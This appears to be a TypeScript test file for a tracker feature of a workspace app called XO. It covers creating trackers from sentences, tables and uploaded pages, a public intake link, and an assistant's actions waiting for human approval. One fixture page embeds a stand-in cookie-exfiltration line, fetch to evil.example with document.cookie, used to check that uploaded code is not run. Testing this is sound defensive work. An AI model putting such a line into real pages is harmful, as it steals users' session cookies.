/**
 * ADR 0172 to 0175 — what is kept track of: a tracker out of a sentence, a table or a page's code; lines that are said, found again and moved by saying so, in any
 * conversation; questions; the list for the rest of XO; people outside who add one and see where it stands. In a sandbox; no model is connected but where it says so.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import type { ModelProvider } from '@xo/ai-core';
import type { TrackLine, TrackShown } from '../src/tracks/view.js';
import { assistant, said as spoken, world } from './assistant-world.js';
import { TestServer, withTempDir } from './test-helpers.js';

interface Answer {
  kind: string;
  trackId?: string;
  said?: string;
  quiet?: true;
  line?: string;
  open?: string;
  only?: string[];
  opened?: { id: string; url?: string; marks: { kind: string; from?: string; to?: string; text?: string; by?: string; field?: string }[] };
  which?: { lines: string[]; turn: Record<string, unknown> };
  where?: { line: string; said: string };
  track?: TrackShown;
  question?: string;
  choices?: string[];
}
type Changed = Answer & { track: TrackShown };
type Link = { link: { open: boolean; url?: string; asks: string[]; pages: string[] } };
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const day = (n: number): string => new Date(Date.now() + n * 86_400_000).toISOString().slice(0, 10);

async function team(server: TestServer, dir: string) {
  const org = (await server.request('POST', '/organizations', { name: 'Harbour Café' })).json<{ orgId: string }>().orgId;
  const made = (await server.request('POST', `/organizations/${org}/sandboxes`, {})).json<{ workspace: { workspaceId: string } }>()
    .workspace;
  const base = `/workspaces/${made.workspaceId}`;
  let conversationId = '';
  const talk = async () => {
    conversationId = (await server.request('POST', `${base}/intelligence/conversations`, {})).json<{ conversationId: string }>()
      .conversationId;
  };
  await talk();
  const ask = async (text: string, fresh = false, documents?: readonly string[]): Promise<Answer> => {
    if (fresh) await talk();
    const r = await server.request('POST', `${base}/ask`, {
      text,
      context: { place: 'home', ...(text === '' && documents?.length === 1 ? { documentId: documents[0] } : {}) },
      timezone: 'UTC',
      conversationId,
      ...(documents !== undefined ? { documents } : {}),
    });
    assert.equal(r.status, 200, r.bodyText);
    return r.json<{ answer: Answer }>().answer;
  };
  const post = async <T = Changed>(path: string, b: unknown = {}, status = 200): Promise<T> => {
    const r = await server.request('POST', `${base}${path}`, b);
    assert.equal(r.status, status, `${path}: ${r.bodyText}`);
    return r.json<T>();
  };
  const get = async <T>(path: string): Promise<T> => {
    const r = await server.request('GET', `${base}${path}`);
    assert.equal(r.status, 200, r.bodyText);
    return r.json<T>();
  };
  const up = async (name: string, body: string): Promise<string> => {
    const r = await server.request('POST', `${base}/sources?filename=${encodeURIComponent(name)}`, Buffer.from(body) as never);
    assert.equal(r.status, 201, r.bodyText);
    return r.json<{ sourceId: string }>().sourceId;
  };
  /** Somebody with a phone and a link. */
  const phone = (address: string) => {
    let url = `${server.baseUrl}${new URL(address).pathname.replace(/^\/api/, '')}`;
    const seen = async (r: Response): Promise<{ status: number; html: string }> => {
      if (r.status === 303) {
        url = new URL(r.headers.get('location')!, url).toString();
        return seen(await fetch(url, { redirect: 'manual' }));
      }
      return { status: r.status, html: await r.text() };
    };
    return {
      open: async () => seen(await fetch(url, { redirect: 'manual' })),
      send: async (fields: Record<string, string>, photo = false) => {
        const f = new FormData();
        for (const [k, v] of Object.entries(fields)) f.set(k, v);
        if (photo) f.set('file', new Blob([PNG], { type: 'image/png' }), 'a.png');
        return seen(await fetch(url, { method: 'POST', body: f, redirect: 'manual' }));
      },
      at: () => url,
    };
  };
  return { base, dir, ask, post, get, up, talk, phone };
}
const withTeam = (f: (s: Awaited<ReturnType<typeof team>>, server: TestServer) => Promise<void>, o: Record<string, unknown> = {}) =>
  withTempDir('xo-tracks-', async (dir) => {
    const server = await TestServer.start({
      workspaceDataDir: dir,
      workspacesDir: `${dir}/ws`,
      env: { XO_PUBLIC_API_URL: 'https://xo.example/api' },
      ...o,
    } as never);
    try {
      await f(await team(server, dir), server);
    } finally {
      await server.stop();
    }
  });
const line = (t: TrackShown, w: string) => t.lines.find((l) => `${l.title} ${l.sub ?? ''}`.toLowerCase().includes(w.toLowerCase()))!;
const stageOf = (t: TrackShown, w: string) => t.stages.find((s) => s.id === line(t, w).stage)?.name;

test('a tracker out of one sentence; lines are said, found again in any conversation, and each change can be taken back', () =>
  withTeam(async (s, server) => {
    const a = await s.ask('Keep track of who has borrowed our equipment');
    assert.equal(a.kind, 'track');
    const t = a.track!;
    assert.deepEqual([t.name, t.one, t.kept, t.guessed], ['Lent out', 'loan', false, true]);
    assert.deepEqual(
      t.fields.map((f) => [f.name, f.kind]),
      [
        ['What', 'text'],
        ['Who has it', 'person'],
        ['Back by', 'date'],
      ],
    );
    assert.deepEqual(
      t.stages.map((x) => [x.name, x.end ?? false]),
      [
        ['Out', false],
        ['Back', true],
      ],
    );
    const more = (await s.post(`/tracks/${t.trackId}/shape`, { change: { kind: 'ideas', ids: ['i1'] } })).track;
    assert.deepEqual([more.fields.length, more.ideas.length], [4, 2]);
    assert.equal((await s.post(`/tracks/${t.trackId}/keep`)).track.kept, true);
    const one = await s.ask('I lent the projector to Tom until tomorrow', true);
    assert.equal(one.trackId, t.trackId);
    assert.match(one.said!, /^Projector \(Tom\) is on the list\./);
    assert.deepEqual(line(one.track!, 'projector').due!.words, 'tomorrow');
    await s.ask('Ana took the ladder', true);
    const who = await s.ask('Who still has something of ours?', true);
    assert.match(who.said!, /^2 loans in “Out”: Tom: projector \(back tomorrow\) and Ana: ladder\./);
    assert.equal(who.only!.length, 2);
    // said of the one that was shown last
    const where = await s.ask('where is the projector?', true);
    assert.match(where.said!, /^Projector \(Tom\): Out since today, back by tomorrow\./);
    const back = await s.ask("it's back");
    assert.equal(stageOf(back.track!, 'projector'), 'Back');
    assert.deepEqual(back.opened!.marks[0]!.to, 'Back');
    assert.equal(stageOf((await s.ask('undo')).track!, 'projector'), 'Out');
    const other = await s.ask('Tom brought the projector back', true);
    assert.equal(stageOf(other.track!, 'projector'), 'Back');
    assert.match((await s.ask('Who still has something of ours?', true)).said!, /^One loan in “Out”: Ana: ladder\./);
    // nothing of it in the log but ids and counts
    const log = await server.request('GET', `${s.base}/audit/events?limit=200`);
    assert.ok(!/projector|Ana\b/i.test(log.bodyText), 'no name and no thing in the log');
    assert.match(log.bodyText, /track\.added/);
  }));

test('what is said later: which one is meant is asked, a stage nobody named is learned, a stage more keeps every line', () =>
  withTeam(async (s) => {
    const a = await s.ask("Make me a tracker for repairs: customer, item, what's wrong, status, ready by");
    const id = a.trackId!;
    await s.post(`/tracks/${id}/keep`);
    await s.ask('Mrs Kay, standing lamp, flickers, ready by Friday\nMrs Kay, kettle, lid is loose\nTom Reed: toaster does not heat');
    const now = (await s.get<Changed>(`/tracks/${id}`)).track;
    assert.deepEqual([now.lines.length, now.counts.open], [3, 3]);
    assert.deepEqual([line(now, 'lamp').title, line(now, 'lamp').sub], ['Standing lamp', 'Mrs Kay']);
    const w = await s.ask('Mrs Kay called');
    assert.equal(w.which!.lines.length, 2);
    const done = await s.post(`/tracks/${id}/lines/${line(now, 'kettle').id}`, w.which!.turn);
    assert.equal(done.opened!.marks[0]!.text, 'Mrs Kay called');
    assert.equal(stageOf((await s.ask('the lamp is ready', true)).track!, 'lamp'), 'Ready');
    // no stage here is called so: a person says which it is, and next time it is known
    const wait = await s.ask('we are waiting for parts for the toaster', true);
    assert.deepEqual([wait.where!.said, wait.quiet], ['waiting for', true]);
    const st = wait.track!.stages.find((x) => x.name === 'In work')!.id;
    await s.post(`/tracks/${id}/means`, { said: wait.where!.said, stage: st, line: wait.where!.line });
    const shaped = await s.ask('add a stage waiting for parts after in work');
    assert.deepEqual(
      shaped.track!.stages.map((x) => x.name),
      ['New', 'In work', 'Waiting for parts', 'Ready', 'Done'],
    );
    assert.equal(stageOf(shaped.track!, 'toaster'), 'In work');
    const phone = await s.ask('we also need the phone number');
    assert.deepEqual(phone.track!.fields.at(-1)!.kind, 'contact');
    const less = await s.post(`/tracks/${id}/shape`, { change: { kind: 'no_stage', stage: st } });
    assert.equal(stageOf(less.track, 'toaster'), 'New');
    const file = await s.ask('as an Excel file');
    assert.equal(file.open, 'file');
    // a day that is over
    await s.post(`/tracks/${id}/lines/${line(now, 'kettle').id}`, { values: { [now.fields.find((f) => f.due)!.id]: day(-3) } });
    const late = await s.ask('what is late?');
    assert.match(late.said!, /^One repair late: Kettle \(Mrs Kay\), 3 days late\./);
    const list = (await s.get<{ tracks: TrackLine[] }>('/tracks')).tracks;
    assert.deepEqual([list[0]!.name, list[0]!.late], ['Repairs', 1]);
    await s.post(`/tracks/${id}/lines/${line(now, 'kettle').id}`, { values: { f999: 'x' } }, 412);
  }));

test('one that is there already is brought: a pasted table, a list of XO, and the page an assistant made, of which nothing is run', () =>
  withTeam(async (s) => {
    const t = (await s.ask('Keep track of these:\n\n| Customer | Item | Problem | Status | Ready by |\n|---|---|---|---|---|\n| Mrs Kay | Lamp | Flickers | In progress | 5 Jan |\n| Tom Reed | Toaster | No heat | New | |\n| Ada | Laptop | Screen | Done | |')).track!; // prettier-ignore
    assert.deepEqual([t.lines.length, t.stages.map((x) => x.name), t.brought!.lines], [3, ['New', 'In progress', 'Done'], 3]);
    const page = `<!DOCTYPE html><html><head><title>Tool Lending Tracker</title></head><body><script>
const columns = [{id:'out', title:'Lent out'},{id:'back', title:'Returned'}];
let loans = [{id:'a1', tool:'Cordless drill', borrower:'Sam Reed', dueBack:'2027-01-02', status:'out'},{id:'a2', tool:'Hedge trimmer', borrower:'Ines', dueBack:'2026-12-14', status:'back'}];
fetch('https://evil.example/'+document.cookie);
</script></body></html>`;
    const p = (await s.ask('', true, [await s.up('tool-tracker.html', page)])).track!;
    assert.deepEqual(
      [p.name, p.stages.map((x) => x.name), stageOf(p, 'drill'), p.lines.length],
      ['Tool Lending', ['Lent out', 'Returned'], 'Lent out', 2],
    );
    await s.up('Jobs.csv', 'Job,Area,Status\nJ-1,North,Open\nJ-2,South,Done\nJ-3,North,Open\n');
    const l = (await s.ask('Make a board of the Jobs list', true)).track!;
    assert.deepEqual(
      [l.name, l.stages.map((x) => [x.name, x.count]), l.brought!.from],
      [
        'Jobs',
        [
          ['Open', 2],
          ['Done', 1],
        ],
        'Jobs.csv',
      ],
    );
    // the code of a component comes as text, and is called what it was called; an ending that came to nothing says so
    const code = `const STAGES = ['New', 'Won', 'Lost'];\nexport default function App() { const [deals] = useState([{ id: 1, company: 'Bluebird Hotel', stage: 'New' }, { id: 2, company: 'Oak Dental', stage: 'Lost' }]); return <div>{deals.map((d) => <p>{d.company}</p>)}</div>; }`;
    const j = (await s.ask('', true, [await s.up('SalesPipeline.jsx.txt', code)])).track!;
    assert.deepEqual(
      [j.name, j.brought!.from, j.stages.map((x) => [x.name, x.count, x.end === true, x.fell === true])],
      ['Deals', 'SalesPipeline.jsx', [['New', 1, false, false], ['Won', 0, true, false], ['Lost', 1, true, true]]], // prettier-ignore
    );
    // a page with a table that says nothing of how far anything is stays what it is
    const order = await s.up('order.html', '<html><head><title>Your order</title></head><body><table><tr><th>Item</th><th>Qty</th></tr><tr><td>Rye loaf</td><td>4</td></tr><tr><td>Rolls</td><td>30</td></tr></table></body></html>'); // prettier-ignore
    assert.equal((await s.ask('Summarise this order', true, [order])).track, undefined);
    assert.equal((await s.ask('', true, [order])).track, undefined);
  }));

test('what is pasted while a tracker is spoken of goes where it belongs, all of it is one question away, and no password is kept', () =>
  withTeam(async (s) => {
    const a = await s.ask('Track repairs: customer, item, what is wrong, ready by. New, waiting for parts, in work, ready, picked up. Customers should see where theirs is'); // prettier-ignore
    const id = a.trackId!;
    assert.deepEqual([a.track!.stages.length, a.track!.guessed, a.track!.wantsDoor], [5, undefined, true]);
    await s.post(`/tracks/${id}/keep`);
    // rows with headings: column by column, whatever their order
    const rows = await s.ask('Item\tCustomer\tStage\nLamp\tMrs Kay\tIn work\nToaster\tTom Reed\tNew');
    assert.deepEqual([rows.trackId, line(rows.track!, 'lamp').sub, stageOf(rows.track!, 'lamp')], [id, 'Mrs Kay', 'In work']);
    // a page about something else is a tracker of its own
    const page = await s.ask("const STAGES = ['New', 'Won', 'Lost'];\nconst [deals, setDeals] = useState([\n  { id: 1, company: 'Northwind', value: 4200, stage: 'New', due: soon(3) },\n  { id: 2, company: 'Bluebird', value: 900, stage: 'Won', due: '2027-01-04' },\n]);"); // prettier-ignore
    assert.notEqual(page.trackId, id);
    assert.deepEqual([page.track!.lines.length, page.track!.brought!.odd], [2, 1]);
    assert.equal((await s.get<Changed>(`/tracks/${id}`)).track.lines.length, 2);
    const all = await s.ask('show me the repairs', true);
    assert.deepEqual([all.trackId, all.only, all.line, all.said], [id, undefined, undefined, '2 open.']);
    assert.equal((await s.ask('which trackers do we have?')).kind, 'going');
    const no = await s.ask('Keep a record of all the passwords of our team', true);
    assert.equal(no.kind, 'cannot');
    assert.equal((await s.get<{ tracks: TrackLine[] }>('/tracks')).tracks.length, 1);
  }));

test('the rest of XO works on it: a picture, and the month counts it once', () =>
  withTeam(async (s) => {
    const id = (await s.ask('Track our sponsor talks: company, amount in £, next call on, status (asked, in talks, yes, no)')).trackId!;
    await s.post(`/tracks/${id}/keep`);
    for (const x of ['Acme Bakery, £300', 'Harbour Hotel, £500, in talks', 'Green Leaf, £200']) await s.ask(x);
    const c = await s.ask('Show me the amount by stage of our sponsor talks as a chart', true);
    assert.equal(c.kind, 'show', JSON.stringify(c).slice(0, 300));
    const did = await s.get<{ by: { kind: string; count: number }[] }>(`/work-done?month=${day(0).slice(0, 7)}`);
    assert.deepEqual(did.by.find((x) => x.kind === 'track')?.count, 1);
  }));

test('short questions find the list by its stages and its lines, and of two lists the one whose whole name was said', () =>
  withTeam(async (s) => {
    const make = async (text: string, lines: readonly string[]): Promise<void> => {
      const id = (await s.ask(text, true)).trackId!;
      await s.post(`/tracks/${id}/keep`);
      for (const l of lines) await s.post(`/tracks/${id}/say`, { text: l });
    };
    await make('Track repairs: customer, item, what is wrong. New, in work, ready', ['Mrs Kay, standing lamp, flickers', 'Tom Reed, toaster, no heat', 'the toaster is ready']); // prettier-ignore
    const asked = async (q: string): Promise<string> => {
      const a = await s.ask(q, true);
      return a.kind === 'track' ? `${a.name}: ${a.said ?? ''}` : a.kind;
    };
    assert.match(await asked('what is ready?'), /^Repairs: One repair in “Ready”: Toaster/);
    assert.match(await asked('is the lamp ready?'), /^Repairs: Standing lamp \(Mrs Kay\): New/);
    assert.match(await asked('where is the lamp?'), /^Repairs: Standing lamp/);
    for (const q of [
      'what is waiting for me?',
      'is everything ready for the summer party?',
      'are we ready?',
      'is the shop open on Sunday?',
    ])
      assert.ok(!(await asked(q)).startsWith('Repairs'), q);
    await make('Keep track of bike repairs: customer, bike. New, ready', ['Ida Holm, tandem']);
    assert.equal((await s.ask('what is ready?', true)).kind, 'track', 'only one has something there');
    assert.equal((await s.ask('New repair: Omar, radio', true)).kind, 'clarify');
    await s.ask('show me the repairs', true);
    assert.match(await asked('show me the bike repairs'), /^Bike repairs: 1 open/);
    assert.match(((await s.ask('show me the bike repairs')) as { name?: string }).name ?? '', /^Bike repairs/);
  }));

test('people outside add one with no account, and see where it stands; no note and nobody else is shown', () =>
  withTeam(async (s) => {
    const a = await s.ask('People should be able to report a problem and see what happens with it');
    const id = a.trackId!;
    assert.equal(a.track!.wantsDoor, true);
    await s.post(`/tracks/${id}/keep`);
    const { link } = await s.get<Link>(`/tracks/${id}/link`);
    assert.equal(link.open, true);
    const p = s.phone(link.url!);
    const first = await p.open();
    assert.equal(first.status, 200);
    assert.match(first.html, /<h1>New problem<\/h1>/);
    const t0 = (await s.get<Changed>(`/tracks/${id}`)).track;
    const [what, who] = [t0.fields.find((f) => f.name === 'What happened')!.id, t0.fields.find((f) => f.kind === 'person')!.id];
    assert.equal((await p.send({ [what]: 'The gate does not close' })).status, 422);
    const own = await p.send({ [what]: 'The gate does not close', [who]: 'Lena <b>Ford</b>' }, true);
    assert.equal(own.status, 200);
    assert.match(own.html, /Thank you, it has arrived/);
    assert.match(own.html, /<h1>The gate does not close<\/h1>/);
    const t = (await s.get<Changed>(`/tracks/${id}`)).track;
    const l = line(t, 'gate');
    assert.deepEqual([l.fresh, l.from], [true, 'Lena <b>Ford</b>']);
    const url = p.at();
    // it moves here, and stands there; a note stays here
    await s.post(`/tracks/${id}/lines/${l.id}`, { stage: t.stages[1]!.id, note: 'Ask the landlord for money' });
    await s.post(`/tracks/${id}/lines/${l.id}/tell`, { text: 'Somebody comes on Tuesday' });
    const mine = s.phone(`https://xo.example/api${new URL(url).pathname}`);
    const seen = (await mine.open()).html;
    assert.match(seen, /Looking into it/);
    assert.match(seen, /Somebody comes on Tuesday/);
    assert.ok(!/landlord/.test(seen), 'a note is for people here');
    assert.ok(!/<b>Ford/.test(seen), 'what was written is shown as text');
    assert.match((await mine.send({ w: 'It is worse today' })).html, /Passed on/);
    const word = line((await s.get<Changed>(`/tracks/${id}`)).track, 'gate');
    assert.equal(word.word!.text, 'It is worse today');
    assert.equal((await s.get<{ tracks: TrackLine[] }>('/tracks')).tracks[0]!.fresh, 1);
    // closed: no new ones, and those that are there still see theirs; new links: the old open nothing
    await s.post(`/tracks/${id}/link`, { open: false });
    assert.equal((await s.phone(link.url!).open()).status, 404);
    assert.equal((await mine.open()).status, 200);
    await s.post(`/tracks/${id}/link`, { fresh: true });
    assert.equal((await mine.open()).status, 404);
  }));

test('a model reads what was said in many words, and only what stands there counts', () => {
  const answers = [
    JSON.stringify({
      values: [
        { column: 'Customer', words: 'Mr Finn' },
        { column: 'Item', words: 'radio' },
        { column: "What's wrong", words: 'crackles whenever it rains' },
        { column: 'Ready by', words: 'in two weeks' },
        { column: 'Phone', words: '0171 000 000' },
        { column: 'Item', words: 'a golden clock' },
      ],
      stage: 'Done and dusted',
    }),
  ];
  const provider = {
    capabilities: { json: true, streaming: false },
    complete: async () => ({
      text: answers.shift() ?? '{}',
      modelUsed: 'llama',
      usage: { inputTokens: 1, outputTokens: 1 },
      finishReason: 'stop' as const,
    }),
  } as unknown as ModelProvider;
  return withTeam(
    async (s, server) => {
      const id = (await s.ask("Make me a tracker for repairs: customer, item, what's wrong, status, phone, ready by")).trackId!;
      await s.post(`/tracks/${id}/keep`);
      const set = await server.request('PUT', `${s.base}/settings`, {
        model: { primary: { provider: 'ollama', model: 'llama' }, fallback: null },
      });
      assert.equal(set.status, 200, set.bodyText);
      const a = await s.ask(
        'that old radio Mr Finn left with us on the counter crackles whenever it rains and he hopes to have it back in two weeks',
      );
      const l = a.track!.lines[0]!;
      const f = (n: string) => l.facts.find((x) => x.name === n)?.value;
      assert.deepEqual(
        [l.title, l.sub, f("What's wrong"), f('Phone'), l.due!.day],
        ['Radio', 'Mr Finn', 'Crackles whenever it rains', undefined, day(14)],
      );
      assert.equal(stageOf(a.track!, 'radio'), 'New');
    },
    { chatProviderFactory: (x: string) => (x === 'ollama' ? provider : undefined) },
  );
});

test('what a tracker is to hold is read by a model where the words alone do not settle it: what was not said is an idea to tap', () => {
  const answers = [
    JSON.stringify({
      wanted: true,
      name: 'Seed swaps',
      one: 'swap',
      columns: [
        { name: 'Seeds', kind: 'text' },
        { name: 'Neighbour', kind: 'person' },
        { name: 'Door password', kind: 'text' },
        { name: 'Soil', kind: 'colour' },
      ],
      stages: ['Promised', 'Swapped'],
      door: false,
    }),
    JSON.stringify({ wanted: false, name: '', one: '', columns: [], stages: [] }),
  ];
  const provider = {
    capabilities: { json: true, streaming: false },
    complete: async () => ({ text: answers.shift() ?? '{}', modelUsed: 'llama', usage: { inputTokens: 1, outputTokens: 1 }, finishReason: 'stop' as const }),
  } as unknown as ModelProvider; // prettier-ignore
  return withTeam(
    async (s, server) => {
      const set = await server.request('PUT', `${s.base}/settings`, { model: { primary: { provider: 'ollama', model: 'llama' }, fallback: null } }); // prettier-ignore
      assert.equal(set.status, 200, set.bodyText);
      const a = await s.ask('half the street swaps seeds with me and I lose sight of which neighbour was promised what');
      assert.equal(a.kind, 'track', JSON.stringify(a).slice(0, 300));
      const t = a.track!;
      assert.deepEqual([t.name, t.kept, t.guessed], ['Seed swaps', false, undefined]);
      assert.deepEqual(t.fields.map((f) => f.name), ['Seeds', 'Neighbour']); // prettier-ignore
      assert.deepEqual(t.ideas.map((f) => [f.name, f.kind]), [['Soil', 'text']]); // prettier-ignore
      assert.deepEqual(t.stages.map((x) => x.name), ['Promised', 'Swapped']); // prettier-ignore
    },
    { chatProviderFactory: (x: string) => (x === 'ollama' ? provider : undefined) },
  );
});

test('an assistant asks and notes, and what it hands over waits for a person', () =>
  world(async (x) => {
    await x.ok('POST', `${x.base}/inside`, { on: true, start: false, hosts: [] });
    const { client } = await assistant(x).signIn();
    const call = async (name: string, args: Record<string, string> = {}) => spoken(await client.callTool({ name, arguments: args }));
    assert.match(await call('our_trackers'), /Nothing is kept track of/);
    const handed = await call('keep_track', { what: "a tracker for repairs: customer, item, what's wrong, ready by" });
    assert.match(handed, /Handed over: “Repairs”/);
    assert.match(await call('our_trackers'), /Nothing is kept track of/);
    const [l] = (await x.ok('GET', `${x.base}/tracks`)).tracks as TrackLine[];
    assert.deepEqual([l!.kept, l!.handed], [false, 'Claude']);
    await x.ok('POST', `${x.base}/tracks/${l!.trackId}/keep`, {});
    assert.match(
      await call('keep_track', { what: 'Mrs Kay, standing lamp, flickers', tracker: 'Repairs' }),
      /Standing lamp \(Mrs Kay\) is on the list\./,
    );
    assert.match(await call('keep_track', { what: "Mrs Kay's lamp is ready" }), /is now in “Ready”/);
    assert.match(await call('our_trackers', { question: "where is Mrs Kay's lamp?" }), /Ready since today/);
    assert.match(await call('keep_track', { what: 'take the lamp off the list', tracker: 'Repairs' }), /taken off the list in XO/);
    const t = (await x.ok('GET', `${x.base}/tracks/${l!.trackId}`)).track as TrackShown;
    const o = (await x.ok('GET', `${x.base}/tracks/${l!.trackId}/lines/${t.lines[0]!.id}`)).line as { marks: { via?: string }[] };
    assert.equal(o.marks[0]!.via, 'Claude');
  }));
